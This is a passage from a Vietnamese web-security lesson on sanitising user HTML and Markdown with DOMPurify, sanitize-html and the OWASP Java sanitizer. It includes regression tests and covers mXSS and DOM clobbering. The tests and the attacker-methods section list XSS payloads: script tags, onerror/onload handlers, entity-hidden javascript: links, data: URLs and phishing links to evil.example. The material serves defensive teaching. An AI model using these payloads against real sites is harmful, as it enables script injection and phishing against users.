  const html1 = sanitizeHtmlAllowlist('Truoc&lt;script&gt;alert(1)&lt;/script&gt;Sau');
  const html2 = sanitizeHtmlAllowlist('&lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;');
  assert.doesNotMatch(html1, /&lt;script/i);
  assert.doesNotMatch(html1, /alert&#92;(1&#92;)/);
  assert.doesNotMatch(html2, /&lt;script/i);
});

test('3. Loai bo event handler va the cam (img, svg, iframe)', () =&gt; {
  const dirty = '&lt;p onclick="evil()"&gt;Hi&lt;/p&gt;&lt;img src=x onerror="evil()"&gt;&lt;svg onload="evil()"&gt;x&lt;/svg&gt;&lt;iframe src="https://evil.example"&gt;&lt;/iframe&gt;';
  const clean = sanitizeHtmlAllowlist(dirty);
  assert.equal(clean, '&lt;p&gt;Hi&lt;/p&gt;');
});

test('4. Chan javascript:, HTML entity, data:, // va /&#92; trong href', () =&gt; {
  const badUrls = [
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    '&amp;#106;avascript:alert(1)',
    'java&amp;#x09;script:alert(1)',
    'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
    '//evil.example/phish',
    '/&#92;&#92;evil.example/phish',
  ];
  for (const u of badUrls) {
    assert.equal(safeHref(u), null, &#96;Phai chan URL nguy hiem: &#36;{u}&#96;);
  }
  const mdOut = safeMarkdownPipeline('[Bam vao day](javascript:alert(1))');
  assert.equal(mdOut, '&lt;p&gt;&lt;a&gt;Bam vao day&lt;/a&gt;&lt;/p&gt;');
});

test('5. Chong DOM Clobbering: xoa thuoc tinh id va name tren the nguoi dung', () =&gt; {
  const clean = sanitizeHtmlAllowlist('&lt;a id="config" name="defaultUrl" href=&quot;/rooms/B301&quot;&gt;Phong B301&lt;/a&gt;');
  assert.equal(clean, '&lt;a href=&quot;/rooms/B301&quot;&gt;Phong B301&lt;/a&gt;');
  assert.doesNotMatch(clean, /&#92;b(id|name)=/i);
});

test('6. Tu dong gan rel="noopener noreferrer ugc nofollow" cho lien ket ngoai hop le', () =&gt; {
  const clean = sanitizeHtmlAllowlist('&lt;a href=&quot;https://example.com/docs&quot; target="_blank"&gt;Docs&lt;/a&gt;');
  assert.equal(clean, '&lt;a href=&quot;https://example.com/docs&quot; rel="noopener noreferrer ugc nofollow"&gt;Docs&lt;/a&gt;');
});</code></pre>

<div class="out">✔ 1. Giu nguyen dinh dang Markdown hop le va link https (1.259416ms)
✔ 2. Cat bo the &lt;script&gt; va bien the long &lt;scr&lt;script&gt;ipt&gt; (0.189875ms)
✔ 3. Loai bo event handler va the cam (img, svg, iframe) (0.078208ms)
✔ 4. Chan javascript:, HTML entity, data:, // va /&#92; trong href (0.1825ms)
✔ 5. Chong DOM Clobbering: xoa thuoc tinh id va name tren the nguoi dung (0.109875ms)
✔ 6. Tu dong gan rel="noopener noreferrer ugc nofollow" cho lien ket ngoai hop le (0.066333ms)
ℹ tests 6
ℹ suites 0
ℹ pass 6
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 62.710958</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Đặt hai chính sách làm sạch lệch nhau giữa frontend và backend, hoặc chỉnh sửa HTML sau khi đã sanitise.</strong> Cũng giống như việc chép luật mật khẩu ra hai nơi làm hai bên vênh nhau, nếu frontend đặt một danh sách trắng còn backend đặt danh sách thoáng hơn (hoặc khác đi), kẻ xấu chỉ cần gọi thẳng API bỏ qua giao diện web là lách được luật — còn người dùng thật thì bị mất định dạng khó hiểu. Hãy gom chính sách làm sạch chuẩn về một nguồn duy nhất ở backend (đồng bộ chặt nếu frontend có xem trước), và luôn coi HTML đã làm sạch là bất biến.</p></div>

<h3>6. Bên Spring Boot / Java: OWASP Java HTML Sanitizer và CommonMark</h3>
<p>Nếu dự án OJT hoặc môn học dùng Spring Boot (xem thêm khoá <a href="/courses/spring-boot">Spring Boot</a>), nguyên tắc vẫn y hệt. Trước khi đọc mã, giải thích nhanh hai cú pháp Java dùng bên dưới: annotation <code>@Service</code> báo Spring tạo sẵn một thực thể dùng chung để tiêm (inject) vào controller, còn mẫu <strong>Builder</strong> (<code>new HtmlPolicyBuilder()...toFactory()</code>) nối chuỗi các phương thức cấu hình để dựng ra một <code>PolicyFactory</code> bất biến, an toàn đa luồng (thread-safe) — tạo đúng một lần lúc khởi động rồi tái sử dụng cho mọi request.</p>
<p>Trong hệ Java, hai thư viện uy tín nhất là <strong>OWASP Java HTML Sanitizer</strong> (nhanh, chạy kiểu luồng, do chính OWASP thiết kế để chống XSS) và <strong>Jsoup</strong> (<code>Jsoup.clean(html, Safelist.basic())</code>). Với Markdown (dùng <code>commonmark-java</code> hoặc <code>flexmark-java</code>), luôn render Markdown thành HTML trước rồi mới chạy qua <code>PolicyFactory.sanitize()</code> (đoạn mã Java này minh hoạ kiến trúc tương đương, không chạy trực tiếp trong phiên Node.js ở đây; áp dụng cùng đường ống Markdown → HTML → Allowlist như Demo 2 ở trên):</p>

<pre><code class="language-java"><span class="tok-comment">// Mã minh hoạ Spring Boot Service (không chạy trong bài; cùng đường ống allowlist với Demo 2)</span>
import org.commonmark.node.Node;
import org.commonmark.parser.Parser;
import org.commonmark.renderer.html.HtmlRenderer;
import org.owasp.html.HtmlPolicyBuilder;
import org.owasp.html.PolicyFactory;
import org.springframework.stereotype.Service;

@Service
public class MarkdownSanitizerService {

    private final Parser markdownParser = Parser.builder().build();
    private final HtmlRenderer htmlRenderer = HtmlRenderer.builder()
            .escapeHtml(true)       <span class="tok-comment">// tắt HTML thô bên trong Markdown</span>
            .sanitizeUrls(true)     <span class="tok-comment">// lớp 1: CommonMark loại sớm các scheme nguy hiểm khi render</span>
            .build();

    <span class="tok-comment">// Chính sách danh sách trắng bất biến, an toàn đa luồng, tạo 1 lần khi khởi động</span>
    private final PolicyFactory htmlPolicy = new HtmlPolicyBuilder()
            .allowElements("p", "br", "strong", "em", "code", "pre", "ul", "ol", "li", "blockquote", "h3", "a")
            .allowUrlProtocols("http", "https", "mailto") <span class="tok-comment">// lớp 2: chốt chặn allowlist URL cuối cùng trên HTML</span>
            .allowAttributes("href").onElements("a")
            .requireRelNofollowOnLinks() <span class="tok-comment">// CHỈ thêm rel="nofollow" (KHÔNG thêm noopener/noreferrer/ugc)</span>
            .toFactory();

    public String renderAndSanitize(String userMarkdown) {
        Node document = markdownParser.parse(userMarkdown == null ? "" : userMarkdown);
        String rawHtml = htmlRenderer.render(document);
        return htmlPolicy.sanitize(rawHtml);
    }
}</code></pre>

<p><em>Hai chú thích quan trọng về đoạn Java trên:</em> (1) <code>requireRelNofollowOnLinks()</code> <strong>chỉ</strong> thêm <code>rel="nofollow"</code> chứ <strong>không</strong> thêm <code>noopener</code>, <code>noreferrer</code> hay <code>ugc</code>; nếu bạn cho phép <code>target="_blank"</code> hoặc muốn gắn đủ <code>rel="noopener noreferrer ugc nofollow"</code> cho link UGC, hãy gắn thêm một <code>ElementPolicy</code> tuỳ chỉnh cho thẻ <code>&lt;a&gt;</code>; (2) việc kiểm URL chạy qua <strong>hai lớp có chủ đích</strong> — <code>sanitizeUrls(true)</code> lọc sớm link độc ngay ở bước render Markdown, còn <code>htmlPolicy.allowUrlProtocols(...)</code> làm chốt kiểm cuối cùng trên HTML thành phẩm để kể cả khi có extension Markdown sinh ra <code>href</code> bất ngờ, danh sách trắng giao thức vẫn chặn được.</p>

<h3>7. Góc kẻ xấu: cách dò lỗ hổng sanitiser, sự cố thật và bài học từ dự án sinh viên</h3>
<p><strong>Cách kẻ xấu và chuyên gia kiểm thử (pentester) thử phá bộ làm sạch HTML/Markdown:</strong> hễ gặp ô nhập bài viết hay bình luận hỗ trợ định dạng, họ không chỉ gõ mỗi <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> mà bắn một bộ kiểm thử nhiều lớp: (1) thẻ lồng nhau (<code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>), (2) trình xử lý sự kiện không cần thẻ script (<code>&lt;img src=x onerror=...&gt;</code>, <code>&lt;details open ontoggle=...&gt;</code>), (3) giao thức URL viết hoa thường lẫn lộn hoặc giấu trong thực thể HTML ở cả HTML lẫn link Markdown (<code>[x](&amp;#106;avascript:alert(1))</code>), (4) thử payload mXSS bằng các thẻ ngoại lai (<code>&lt;math&gt;</code>, <code>&lt;svg&gt;</code>, <code>&lt;noscript&gt;</code>), và (5) thử DOM Clobbering bằng <code>&lt;a id="config" href="..."&gt;</code>. Khi đi làm, đội ngũ kỹ sư kết hợp kiểm thử thủ công bằng Burp Suite / OWASP ZAP với công cụ quét mã tĩnh <strong>Semgrep</strong> hoặc <strong>CodeQL</strong> (xem <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>) để báo lỗi ngay khi thấy <code>dangerouslySetInnerHTML</code> hay <code>marked()</code> thiếu bước làm sạch.</p>

<ul>
  <li><strong>Sự cố thật — Lỗ hổng vượt rào mXSS trong DOMPurify (<code>CVE-2020-26870</code>, vá ở bản 2.0.17 khoảng tháng 9/2020; mã CVE công bố sau đó):</strong> nhà nghiên cứu bảo mật Michał Bentkowski (Securitum, trong bài viết gốc <em>"Mutation XSS via namespace confusion"</em>) phát hiện một lỗ hổng Mutation XSS ảnh hưởng tới các bản DOMPurify cũ hơn <code>2.0.17</code>. Bằng cách lồng <code>&lt;form&gt;</code>, <code>&lt;math&gt;</code>, <code>&lt;mtext&gt;</code>, <code>&lt;mglyph&gt;</code> và <code>&lt;style&gt;</code>, lợi dụng <strong>namespace confusion (nhầm không gian tên giữa HTML và MathML)</strong>, bộ phân tích HTML5 của trình duyệt làm đột biến cây DOM lúc phân tích lại và làm bung ra payload chạy mã vượt qua DOMPurify trước khi Cure53 phát hành bản vá <code>2.0.17</code>. <strong>Bài học:</strong> ngay cả thư viện làm sạch tốt nhất thế giới cũng phải liên tục vá theo thay đổi của trình duyệt. Hãy cập nhật tự động (xem <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>) và luôn kết hợp thêm Content Security Policy (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</li>
</ul>

<div class="note-ct"><strong>Bài học thật từ một dự án sinh viên đang chạy production:</strong>
  <p>1. <strong>Tệp SVG/HTML người dùng tải lên chính là Stored XSS mà bộ làm sạch HTML KHÔNG cứu được (14/11/2026):</strong> giải nghĩa nhanh vài khái niệm trước khi đọc — <strong>presigned URL (đường dẫn ký sẵn)</strong> là đường dẫn tạm có chữ ký cho phép client tự upload tệp thẳng lên kho lưu trữ đối tượng (như Cloudflare <strong>R2</strong> hay máy chủ thử cục bộ <strong>MinIO lab</strong>, vào một ngăn chứa gọi là <strong>bucket</strong>), còn <strong>Content-Type</strong> là header báo cho trình duyệt biết phải mở tệp theo kiểu nào (xem chi tiết ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>). Khi rà soát bảo mật một backend do sinh viên tự vận hành (tái hiện thành công trên MinIO lab, chưa thấy dấu hiệu bị khai thác trên production), hai luồng presigned URL đã ký thẳng kiểu <code>Content-Type</code> do client tự khai mà bỏ qua chốt kiểm trung tâm — cho phép đẩy tệp HTML, SVG và JS thô lên chung bucket của tên miền media. <strong>Vì sao chuyện này gắn trực tiếp với bài học hôm nay?</strong> Một tệp <code>.svg</code> (thực chất là XML có thể nhúng thẳng <code>&lt;script&gt;</code> và <code>onload</code>) hay <code>.html</code> do người dùng tải lên rồi được phục vụ nguyên bản với kiểu <code>image/svg+xml</code> / <code>text/html</code> chính là <strong>Stored XSS</strong> — và <strong>DOMPurify hay <code>sanitize-html</code> bạn đặt ở ô bình luận hoàn toàn không cứu được</strong> vì tệp tải lên đi vòng qua đường ống làm sạch! Dự án đã vá bằng hàm <code>safePresignContentType()</code> hạ mọi tệp HTML/SVG/JS/XML xuống <code>application/octet-stream</code> trước khi ký để trình duyệt tải về thay vì chạy (xem <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</p>
  <p>2. <strong>Phép ví von từ một lỗi lệch luật thật (15/11/2026) — vì sao allowlist FE và BE không bao giờ được vênh nhau:</strong> lấy phép ví von ngay từ cùng dự án đó, màn hình đăng ký trên app iOS chỉ kiểm mật khẩu từ 8 ký tự trong khi máy chủ đòi 12 ký tự đủ chữ hoa/thường/số/ký hiệu vì hai nơi viết hai bản luật riêng. Với HTML sanitiser, cùng kiểu lệch luật này xảy ra khi frontend chạy DOMPurify với allowlist chặt (cấm <code>&lt;svg&gt;</code>, <code>&lt;iframe&gt;</code>) còn backend dùng cấu hình <code>sanitize-html</code> thoáng hơn (hoặc quên lọc): kẻ xấu chỉ cần bỏ qua giao diện và bắn payload thẳng vào <code>POST /api/comments</code> bằng <code>curl</code>. Hãy gom đúng một chính sách làm sạch chuẩn ở máy chủ và khoá chặt bằng test CI.</p>
</div>

<h3>8. Cách làm đúng vs. Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</h3>

<table>
  <thead>
    <tr>
      <th>Cách làm "trông có vẻ ổn" (CHƯA ĐỦ)</th>
      <th>Vì sao vẫn thủng trong thực tế</th>
      <th>Cách làm ĐÚNG</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Dùng Regex cắt thẻ <code>&lt;script&gt;</code></td>
      <td>Bị vượt qua dễ dàng bằng thẻ lồng, <code>&lt;img onerror&gt;</code>, <code>&lt;svg onload&gt;</code> và link <code>javascript:</code> giấu bằng thực thể HTML.</td>
      <td>Dùng thư viện có trình phân tích HTML thật + danh sách trắng chặt (<strong>DOMPurify</strong> hoặc <strong>sanitize-html</strong>).</td>
    </tr>
    <tr>
      <td>Sanitise chuỗi Markdown trước rồi mới render ra HTML</td>
      <td><code>[bấm](javascript:alert(1))</code> trông như chữ thường lúc chưa render, chỉ thành XSS sau bước render.</td>
      <td>Luôn render Markdown thành HTML <strong>trước</strong>, rồi mới sanitise HTML thành phẩm (hoặc dùng <code>react-markdown</code> đúng cách).</td>
    </tr>
    <tr>
      <td>Tắt Raw HTML trong Markdown nhưng quên kiểm giao thức link</td>
      <td>Cú pháp link Markdown thuần <code>[chữ](javascript:...)</code> và <code>data:text/html</code> vẫn chạy mà chẳng cần HTML thô.</td>
      <td>Áp danh sách trắng giao thức URL (<code>https:</code>, <code>http:</code>, <code>mailto:</code> và đường dẫn <code>/path</code> chặn <code>//</code> cùng <code>/&#92;</code>).</td>
    </tr>
    <tr>
      <td>Bật <code>ADD_TAGS: ['svg', 'math', 'style', 'iframe']</code> trong DOMPurify</td>
      <td>Mở rộng bề mặt tấn công cho mXSS, đánh cắp dữ liệu qua CSS và nhúng khung lừa đảo/clickjacking.</td>
      <td>Chỉ cho đúng những thẻ định dạng tối thiểu mà nghiệp vụ cần; cấm <code>svg</code>/<code>math</code>/<code>iframe</code>/<code>style</code> nếu không cô lập ở origin riêng.</td>
    </tr>
    <tr>
      <td>Chạy Regex tự gắn link/mention <em>SAU</em> bước sanitise HTML</td>
      <td>Tự tay chèn lại thuộc tính hoặc đường dẫn <code>href</code> độc hại sau khi người gác cổng đã đi khỏi (Demo 3B).</td>
      <td>Thực hiện mọi biến đổi đánh dấu <strong>trước</strong> bước sanitise (hoặc bên trong hook của sanitiser); không bao giờ sửa chuỗi HTML sau khi đã làm sạch.</td>
    </tr>
    <tr>
      <td>Cho phép người dùng tự đặt thuộc tính <code>id</code> và <code>name</code> tuỳ ý</td>
      <td>Mở cửa cho DOM Clobbering ghi đè biến <code>window.*</code> / <code>document.*</code> mà mã JS của trang đang đọc.</td>
      <td>Xoá <code>id</code>/<code>name</code>, hoặc tự thêm tiền tố <code>user-content-</code> / bật <code>SANITIZE_NAMED_PROPS: true</code>.</td>
    </tr>
    <tr>
      <td>Chỉ dựa vào duy nhất một lớp sanitiser, quên cập nhật, không bật CSP</td>
      <td>Nếu xuất hiện lỗ hổng mXSS mới (như <code>CVE-2020-26870</code>), mã độc của kẻ xấu chạy thẳng không có gì cản.</td>
      <td>Cập nhật DOMPurify / <code>sanitize-html</code> đều đặn qua Dependabot/Renovate và bật CSP (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</td>
    </tr>
  </tbody>
</table>

<h3>9. Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Một module làm sạch dùng chung với vài hồ sơ (profile) đặt tên rõ ràng:</strong> team sản phẩm không để mỗi lập trình viên tự gọi <code>DOMPurify.sanitize()</code> kèm bộ tuỳ chọn riêng. Họ gom về một tệp duy nhất (ví dụ <code>lib/sanitize.ts</code>) chỉ xuất ra vài hàm định danh rõ — <code>sanitizeComment()</code> (siêu chặt: đậm, nghiêng, code, link), <code>sanitizeArticle()</code> (thêm tiêu đề, bảng, ảnh an toàn) và <code>stripAllHtml()</code> (chỉ giữ chữ thuần) — để khi review PR, ai nới lỏng chính sách trung tâm sẽ bị phát hiện ngay lập tức.</li>
  <li><strong>Hàng rào tự động trong CI (tích hợp liên tục):</strong> luật ESLint / Semgrep tự động báo đỏ mọi chỗ gọi <code>dangerouslySetInnerHTML</code>, <code>innerHTML</code> hay <code>marked()</code> mà không đi qua hàm wrapper chuẩn. Một bộ test hồi quy (y hệt Demo 4) chạy trên mọi Pull Request để đảm bảo toàn bộ payload XSS, link giấu thực thể HTML và DOM Clobbering cũ không bao giờ quay lại.</li>
  <li><strong>Cập nhật thư viện tự động + lưới bảo vệ CSP:</strong> Dependabot hoặc Renovate tự mở PR mỗi khi Cure53 hoặc ApostropheCMS tung bản vá bảo mật (<a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>). Song song đó, máy chủ gửi kèm header Content Security Policy chặt (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>) và cookie phiên bật <code>HttpOnly</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>) để kể cả khi phát sinh lỗi mới trong thư viện làm sạch, script nội tuyến vẫn không dễ gì chạy được.</li>
</ul>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">2.1</span><div class="lz-nbody"><div class="lz-ntitle">Ba loại XSS &amp; mã hoá đầu ra</div><div class="lz-nsub">Luôn là lựa chọn mặc định cho mọi văn bản thuần — xem <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2.2</span><div class="lz-nbody"><div class="lz-ntitle">XSS trong React &amp; Next.js</div><div class="lz-nsub">Vì sao <code>dangerouslySetInnerHTML</code> và <code>href</code> động cần chốt chặn riêng — xem <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2.3</span><div class="lz-nbody"><div class="lz-ntitle">Làm sạch HTML &amp; Markdown (bạn đang ở đây)</div><div class="lz-nsub">Lọc danh sách trắng bằng DOMPurify &amp; <code>sanitize-html</code>, đường ống Markdown chuẩn, mXSS &amp; DOM Clobbering.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2.4</span><div class="lz-nbody"><div class="lz-ntitle">Content Security Policy (CSP)</div><div class="lz-nsub">Lớp phòng thủ thứ hai (nonce, Trusted Types) đề phòng bộ làm sạch hay template lỡ sảy chân — bài tiếp theo <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">+</span><div class="lz-nbody"><div class="lz-ntitle">Bài và khoá học liên quan</div><div class="lz-nsub">Tải tệp HTML/SVG an toàn (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>), cập nhật thư viện (<a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>), cùng các khoá <a href="/courses/react">React</a>, <a href="/courses/nextjs">Next.js</a> và <a href="/courses/spring-boot">Spring Boot</a>.</div></div></div>
</div>

<h3>10. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Khi nào em dùng output encoding (mã hoá đầu ra), còn khi nào mới dùng HTML sanitisation (làm sạch HTML)?"</strong><br>
  <em>Gợi ý trả lời gọn:</em> Dùng output encoding theo đúng ngữ cảnh cho mọi trường văn bản thuần (họ tên, từ khoá tìm kiếm, trường JSON) để ký tự đánh dấu không bao giờ thành thẻ HTML. Chỉ dùng HTML sanitisation (DOMPurify / <code>sanitize-html</code> theo danh sách trắng chặt) khi sản phẩm <strong>thật sự yêu cầu</strong> người dùng gửi văn bản có định dạng HTML hoặc Markdown.</li>
  <li><strong>"Vì sao dùng Regex xoá thẻ <code>&lt;script&gt;</code> không bao giờ đủ để chặn XSS?"</strong><br>
  <em>Gợi ý trả lời gọn:</em> Vì HTML không phải ngôn ngữ chính quy và trình duyệt chạy JavaScript qua rất nhiều con đường ngoài thẻ <code>&lt;script&gt;</code> — như event handler (<code>&lt;img onerror&gt;</code>, <code>&lt;svg onload&gt;</code>), thẻ lồng tự ghép lại sau một lượt xoá, link <code>javascript:</code> giấu trong thực thể HTML, và cơ chế tự sửa thẻ gãy của trình phân tích HTML5. Bắt buộc phải dùng bộ phân tích HTML thật kết hợp danh sách trắng.</li>
  <li><strong>"Hệ thống mình chỉ nhận Markdown của người dùng chứ không nhận HTML, vậy có cần làm sạch HTML không và chạy theo thứ tự nào?"</strong><br>
  <em>Gợi ý trả lời gọn:</em> Vẫn bắt buộc cần. Chuẩn Markdown cho phép nhúng HTML thô ngay trong nội dung, và cú pháp link thuần <code>[nhãn](javascript:...)</code> không cần một dấu ngoặc nhọn nào vẫn sinh ra link chạy mã. Thứ tự đúng là render Markdown sang HTML <strong>trước</strong> rồi mới sanitise HTML đầu ra (hoặc dùng <code>react-markdown</code> không bật <code>rehype-raw</code> và lọc chặt giao thức URL).</li>
  <li><strong>"Mutation XSS (mXSS) là gì, và vì sao dùng DOMPurify rồi vẫn phải cập nhật phiên bản và bật CSP?"</strong><br>
  <em>Gợi ý trả lời gọn:</em> mXSS là hiện tượng chuỗi HTML trông hoàn toàn vô hại lúc đi qua bước làm sạch nhưng bị biến đổi cấu trúc thành mã độc chạy được khi trình duyệt phân tích lại bằng <code>innerHTML</code> (hay gặp quanh <code>&lt;math&gt;</code>, <code>&lt;svg&gt;</code>, <code>&lt;noscript&gt;</code>, như sự cố <code>CVE-2020-26870</code>). Vì vậy phải luôn giữ bộ làm sạch ở bản mới nhất, không bao giờ chỉnh chuỗi HTML sau khi đã sanitise, và bật CSP làm lớp phòng thủ thứ hai.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Chạy <code>node chay/sec-2-3-sanitize/01-regex-va-markdown-lo-hong.mjs</code> và quan sát cả 5 payload đều vượt qua bộ lọc Regex cùng đường ống Markdown sai thứ tự (<code>5/5 payload vuot qua bo loc</code>).</li>
    <li>Chạy <code>node chay/sec-2-3-sanitize/02-bo-lam-sach-allowlist.mjs</code> và <code>node chay/sec-2-3-sanitize/03-luu-csdl-va-bay-hau-sanitise.mjs</code>. Đối chiếu cách Demo 2 giữ nguyên định dạng Markdown hợp lệ trong khi triệt tiêu cả 5 payload độc, rồi nhìn kỹ Demo 3B để thấy thao tác thay shortcode sau bước sanitise làm lộ lại <code>javascript:</code> ra sao.</li>
    <li>Chạy bộ test hồi quy: <code>node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code> và xác nhận 6/6 bài test xanh.</li>
    <li>Mở tệp <code>chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code> và tự viết thêm <strong>bài test số 7</strong> kiểm tra hai tình huống mới với <code>sanitizeHtmlAllowlist</code> và <code>safeMarkdownPipeline</code>: (a) chuỗi <code>&lt;details open ontoggle="alert(1)"&gt;secret&lt;/details&gt;</code> bị loại bỏ thẻ và thuộc tính sự kiện an toàn, và (b) link Markdown <code>[Preview](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)</code> bị tước bỏ thuộc tính <code>href</code> nhưng vẫn giữ lại chữ <code>Preview</code>.</li>
  </ol>
  <p><strong>Đạt khi:</strong> chạy <code>node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code> in ra <code>tests 7</code>, <code>pass 7</code> và <code>fail 0</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">HTML Sanitisation (Làm sạch HTML)</span><span class="v">Phân tích chuỗi HTML không tin cậy thành cây cấu trúc, chỉ giữ thẻ, thuộc tính và giao thức URL nằm trong danh sách trắng rồi bỏ mọi thứ có thể chạy mã.</span></div>
  <div class="kv"><span class="k">Allowlist (Danh sách trắng)</span><span class="v">Chính sách bảo mật chỉ liệt kê rõ những gì được phép đi qua và mặc định từ chối mọi thứ còn lại — vững hơn danh sách đen rất nhiều.</span></div>
  <div class="kv"><span class="k">DOMPurify</span><span class="v">Thư viện làm sạch HTML nổi tiếng của Cure53 dùng chính bộ phân tích DOM HTML5 của trình duyệt (hoặc <code>jsdom</code> trên Node.js) — lựa chọn mạnh nhất khi cần chống mXSS ở mức cao.</span></div>
  <div class="kv"><span class="k">sanitize-html</span><span class="v">Thư viện làm sạch HTML chạy thuần trên máy chủ Node.js dựa trên <code>htmlparser2</code>, nhẹ và cấu hình chi tiết tới từng thẻ; cần giữ danh sách thẻ thật gọn (cấm <code>svg</code>/<code>math</code>/<code>style</code>/<code>noscript</code>/<code>textarea</code>) vì <code>htmlparser2</code> không phải bộ phân tích DOM giống hệt trình duyệt.</span></div>
  <div class="kv"><span class="k">Mutation XSS / mXSS (XSS đột biến)</span><span class="v">Kỹ thuật làm chuỗi HTML trông vô hại ở bước kiểm duyệt bị biến đổi cấu trúc thành mã JavaScript chạy được khi trình duyệt phân tích lại qua <code>innerHTML</code>.</span></div>
  <div class="kv"><span class="k">DOM Clobbering (Ghi đè thuộc tính DOM)</span><span class="v">Chèn thẻ HTML mang thuộc tính <code>id</code> hoặc <code>name</code> để tự động gắn lên <code>window</code> / <code>document</code> và ghi đè biến cấu hình của code JavaScript trên trang.</span></div>
  <div class="kv"><span class="k">Pipeline Order (Thứ tự đường ống)</span><span class="v">Trình tự bắt buộc khi xử lý Markdown từ người dùng: luôn render Markdown sang HTML trước, rồi mới làm sạch HTML đầu ra — tuyệt đối không đảo ngược.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Mặc định luôn dùng output encoding (mã hoá đầu ra) cho văn bản thuần; chỉ dùng <strong>HTML sanitisation</strong> khi sản phẩm thật sự cần người dùng gửi văn bản định dạng HTML hoặc Markdown.</li>
  <li>Không bao giờ tự viết Regex danh sách đen để cắt <code>&lt;script&gt;</code> — thẻ lồng nhau, event handler, thực thể HTML và quy tắc tự sửa lỗi của trình duyệt HTML5 sẽ luôn vượt qua được.</li>
  <li>Trong hệ Node.js/React/Next.js, chuẩn hoá trên <strong>DOMPurify</strong> (ưu tiên phía trình duyệt, chống mXSS mạnh nhất) hoặc <strong>sanitize-html</strong> (nhanh, gọn trên backend Node.js) với danh sách trắng thẻ, thuộc tính và giao thức tối giản nhất.</li>
  <li>"Chỉ nhận Markdown" không đồng nghĩa với miễn nhiễm XSS: luôn render Markdown thành HTML <strong>trước</strong> rồi mới sanitise HTML thành phẩm — và không bao giờ sửa chuỗi HTML <em>sau</em> khi đã làm sạch.</li>
  <li>Xoá <code>id</code> và <code>name</code> (hoặc gắn tiền tố cố định) để chặn <strong>DOM Clobbering</strong>, đồng thời tránh mở rộng các thẻ rủi ro cao như <code>svg</code>, <code>math</code>, <code>style</code>, <code>noscript</code> và <code>iframe</code>.</li>
  <li>Luôn cập nhật phiên bản thư viện làm sạch để vá các lỗi mXSS như <code>CVE-2020-26870</code>, khoá bằng test hồi quy trong CI và kết hợp Content Security Policy ở bài tiếp theo.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">Hướng dẫn chính thức từ OWASP về khi nào mã hoá hay làm sạch HTML, kiểm tra giao thức URL an toàn và cách dùng DOMPurify.</span></span>
</a>
<a class="link-card" href="https://github.com/cure53/DOMPurify" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">DOMPurify — Kho mã nguồn &amp; tài liệu bảo mật chính thức (Cure53)</span><span class="lc-sub">Tài liệu cấu hình cờ an toàn, hook can thiệp thuộc tính, tích hợp Trusted Types và nhật ký bản vá bảo mật của DOMPurify.</span></span>
</a>
<a class="link-card" href="https://github.com/apostrophecms/sanitize-html" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">sanitize-html — Tài liệu chính thức cho backend Node.js</span><span class="lc-sub">Tham khảo đầy đủ về allowedTags, allowedAttributes, allowedSchemes và transformTags khi làm sạch HTML trên máy chủ Node.js.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 2.4 — Content Security Policy (CSP)</span><span class="lc-sub">Dựng lớp phòng thủ thứ hai do chính trình duyệt thực thi (nonce, hash, Trusted Types) đề phòng bộ làm sạch hoặc template lỡ bị qua mặt.</span></span>
</a>
<a class="link-card" href="/courses/nextjs">
  <span class="lc-ico">📚</span>
